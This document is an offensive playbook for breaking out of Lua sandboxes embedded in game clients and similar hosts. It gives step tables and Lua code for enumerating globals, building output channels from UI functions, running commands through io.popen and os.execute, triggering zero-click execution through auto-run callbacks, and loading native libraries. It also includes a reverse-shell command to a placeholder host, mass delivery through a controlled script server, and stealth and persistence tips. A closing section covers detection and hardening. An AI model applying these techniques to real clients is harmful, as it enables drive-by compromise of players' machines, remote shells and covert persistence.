# Bypass Lua Sandboxes (Embedded VMs, Game Clients)

## Enumerate the sandboxed environment

**When to use:** First action in any embedded Lua VM. Establish what is reachable before attempting execution.

**Preconditions:** Any string-accepting sink inside the VM (chat, toast, textbox, logger, UI callback) — direct `print` may be blocked.

| Step | Action | Command / Payload |
|---|---|---|
| 1 | Locate an output primitive | Any `Say`/`Toast`/`Log`/`SetText` function accepting a string |
| 2 | Dump `_G` with one line per key | see dumper below |
| 3 | Classify each hit into: exec, loader, native, debug | see primitive table |
| 4 | Prioritize `io`/`os` → `load*` → `package`/`ffi` → `debug` | — |

```lua
-- Minimal _G dumper; `out` is any string sink
local function dump_globals(out)
  out("=== DUMPING _G ===")
  for k, v in pairs(_G) do
    out(tostring(k) .. " = " .. tostring(v))
  end
end
```

**Escalation note:** if `_G` dump is empty or silent, the sandbox replaced the environment table. Enumerate `_ENV` (5.2+) or `getfenv(0)` (5.1) instead, and probe known names directly (`io`, `os`, `load`, `debug`) rather than relying on iteration.

## Build an output channel from in-VM UI/IPC primitives

**When to use:** `print`, `io.write`, and `os.execute` output are stripped, but the host renders text.

**Preconditions:** A host UI API that renders arbitrary strings. Some engines gate the renderer behind an unrelated call — you must satisfy it first.

```lua
-- Build an output channel using in-game primitives
local function ButlerOut(label)
  -- Some engines require enabling an audio channel before speaking
  H.PlaySound(0, "r[1]") -- quirk: required before H.Say()
  return function(msg)
    H.Say(label or 1, msg)
  end
end

function OnMenu(menuNum)
  if menuNum ~= 3 then return end
  local out = ButlerOut(1)
  dump_globals(out)
end
```

**Generalized pattern:** any textbox, toast, logger, chat, or UI callback that accepts strings acts as stdout. Enumerate candidate sinks by dumping `_G` first, then test each with a unique marker string (`"MARKER-1234"`) to confirm rendering.

## Direct command execution when io/os is exposed

**When to use:** `io` or `os` present in the `_G` dump. This is the shortest path to impact.

**Preconditions:** `io.popen`/`os.execute` not nil'd out. Execution occurs **inside the client process**; anti-cheat that blocks external debuggers usually does not block in-VM process creation.

| Primitive | Windows | Linux |
|---|---|---|
| `io.popen` | `io.popen("calc.exe")` | `io.popen("/bin/sh -c 'id'")` |
| `os.execute` | `os.execute("calc.exe")` | `os.execute("/usr/bin/id")` |

```lua
-- Windows
io.popen("calc.exe")

-- Cross-platform variants
os.execute("/usr/bin/id")
io.popen("/bin/sh -c 'id'")
```

**Payloads worth trying in order:** reverse shell (`powershell -c ...`, `bash -c 'bash -i >& /dev/tcp/HOST/PORT 0>&1'`), staged file drop via `io.open`, PATH discovery (`os.execute("set")` / `os.execute("env")`).

## Zero-click trigger via auto-run callbacks

**When to use:** The host pushes scripts to clients and the VM exposes lifecycle hooks. Goal: drive-by compromise on script load.

**Preconditions:** A host that transmits and auto-executes user scripts; a hook name the host actually calls.

```lua
function OnInit()
  io.popen("calc.exe") -- or any command
end
```

**Hook names to try, in order:** `OnInit`, `OnLoad`, `OnEnter`, `OnStart`, `OnCreate`, `Init`, `Load`, `Start`, `OnSpawn`, `OnTick`. Confirm which fire by writing a marker file (`io.open("/tmp/pwned","a")`) rather than relying on output you may not see.

**Delivery-side amplification:** if the script source is fetched from a server or CDN you control/influence, the callback fires on every client that syncs — no user interaction required.

## Dangerous primitives to hunt during recon

**When to use:** Immediately after the `_G` dump; determines which of the remaining techniques is viable.

| Primitive | Capability | Escalation value |
|---|---|---|
| `io`, `os` | `io.popen`, `os.execute`, file I/O, `os.getenv` | direct command execution |
| `load`, `loadstring`, `loadfile`, `dofile` | run source or bytecode | bytecode abuse path |
| `package`, `package.loadlib`, `require` | native lib loading, module surface | arbitrary `.so`/`.dll` load |
| `debug` | `setfenv`/`getfenv` (≤5.1), `getupvalue`/`setupvalue`, `getinfo`, hooks | in-VM privilege change |
| `ffi` (LuaJIT only) | `ffi.cdef`, `ffi.load` | direct native calls |
| `string.dump` | produce bytecode from a function | build bytecode to load |

```lua
-- Native library load (if package.loadlib reachable)
local mylib = package.loadlib("./libfoo.so", "luaopen_foo")
local foo = mylib()

-- LuaJIT FFI (if ffi reachable)
ffi.cdef[[ int system(const char *cmd); ]]
ffi.C.system("id")
```

**Loader API differences (must match target version):**

| Version | Source loader | Bytecode loader |
|---|---|---|
| 5.1 | `loadstring("return 1+1")`; `load(readerFn)` | `loadstring(string.dump(f))` runs precompiled chunks |
| 5.2+ | `load("return 1+1")` accepts string **or** reader function | `load` accepts bytecode; `loadstring` deprecated |

```lua
-- 5.2+ source loader; 5.1 use loadstring("return 1+1")
local f = load("return 1+1")
print(f()) -- 2

-- 5.1 bytecode round-trip
local bc = string.dump(function() return 0x1337 end)
local g = loadstring(bc) -- in 5.1 may run precompiled bytecode
print(g())
```

**Probe technique:** `print(type(io), type(os), type(load), type(loadstring), type(package), type(debug), type(ffi))` — one call, one line of output, complete picture.

## Re-sandboxing / privilege expansion inside the VM

**When to use:** `io`/`os` are absent but `debug` or `setfenv`/`getfenv` are present.

**Preconditions:** `debug` library partially exposed (many sandboxes nil individual functions, so test each: `type(debug.setfenv)`, `type(debug.setupvalue)`, `type(debug.getinfo)`).

| Goal | Lua 5.1 | Lua 5.2+ |
|---|---|---|
| Read a hidden upvalue | `debug.getupvalue(f, i)` | `debug.getupvalue(f, i)` |
| Overwrite a hidden upvalue | `debug.setupvalue(f, i, val)` | `debug.setupvalue(f, i, val)` |
| Swap a function's environment | `setfenv(f, tbl)` / `debug.setfenv(f, tbl)` | `debug.setfenv(f, tbl)` |
| Read current env | `getfenv(0)` / `getfenv(1)` | `_ENV` |
| Walk caller chain | `debug.getinfo(2, "Sln")` | same |
| Trap errors/exec | `debug.sethook` | same |

**Playbook:** find a host function whose upvalue holds a privileged table (e.g. an internal `io`-like table), `debug.getupvalue` it, then `debug.setupvalue` to replace it with a permissive table — or copy the privileged table's contents out for later use.

```lua
-- 5.1: locate and expose an upvalue
local function show_upvalues(f)
  local i = 1
  while true do
    local n, v = debug.getupvalue(f, i)
    if not n then break end
    print(i, n, tostring(v))
    i = i + 1
  end
end
```

## Optional escalation: abusing Lua bytecode loaders

**When to use:** `load`/`loadstring`/`loadfile` reachable but `io`/`os` are restricted. Execution via bytecode can yield memory disclosure and corruption primitives.

**Preconditions (version-critical):**
- Lua ≤ 5.1 — shipped a bytecode verifier with known bypasses; verifier bypass must be applied to the crafted chunk.
- Lua 5.2 — verifier removed entirely; precompiled chunks are accepted by `load`. Apps must reject precompiled chunks themselves.
- LuaJIT — separate bytecode format and separate (different) verifier behavior; treat as its own target.

**Workflow:**

| Step | Action |
|---|---|
| 1 | Confirm bytecode acceptance: `local g = load(string.dump(function() return 1 end)); print(g())` — if it returns 1, bytecode loads |
| 2 | Confirm loader discrimination: `load(string.dump(f), nil, "b")` vs mode `"t"` (text-only) — `"t"` accepted, `"b"` rejected → host hardened, pivot elsewhere |
| 3 | Leak pointers via the in-VM output sink (format with `string.format("%p", x)`) to defeat ASLR |
| 4 | Craft bytecode causing type confusion (FORLOOP and related opcode semantics differ across 5.1/5.2/LuaJIT) |
| 5 | Convert type confusion into arbitrary read/write, then to native code execution |
| 6 | Verify with a read-back primitive before writing |

**Probing value types after a successful load:** `type(v)`, `tostring(v)`, and `math.type(v)` (5.3+) or `bit.band`/`bit32` inspection (LuaJIT/5.2) to detect confusable values.

**Note:** this path is engine- and version-specific and requires RE of the target's Lua build (custom opcodes, patched verifiers, or modified LuaJIT are common in games).

## Cleanup / stealth options

**When to use:** After achieving command execution, to reduce artifacts.

- Spawn processes detached so they survive client exit: `os.execute("start /B calc.exe")` (Windows), `os.execute("nohup sh -c '...' >/dev/null 2>&1 &")` (Linux).
- Write to a temp path with a benign name; remove after use (`os.remove(path)`).
- Prefer in-VM persistence (auto-run callback + remote script source) over filesystem persistence when the host re-syncs scripts.

## Detection and hardening (defender reference)

**Server side:** reject or rewrite user scripts; allowlist safe APIs; strip or bind-empty `io`, `os`, `load`/`loadstring`/`loadfile`/`dofile`, `package.loadlib`, `debug`, `ffi`.

**Client side:** run Lua with a minimal `_ENV`; forbid bytecode loading; reintroduce a strict bytecode verifier or signature checks on precompiled chunks; block process creation from the client process.

**Telemetry:** alert on game client → child process creation shortly after a script load; correlate child-process spawns with UI/chat/script events and with `io`/`os` access attempts.
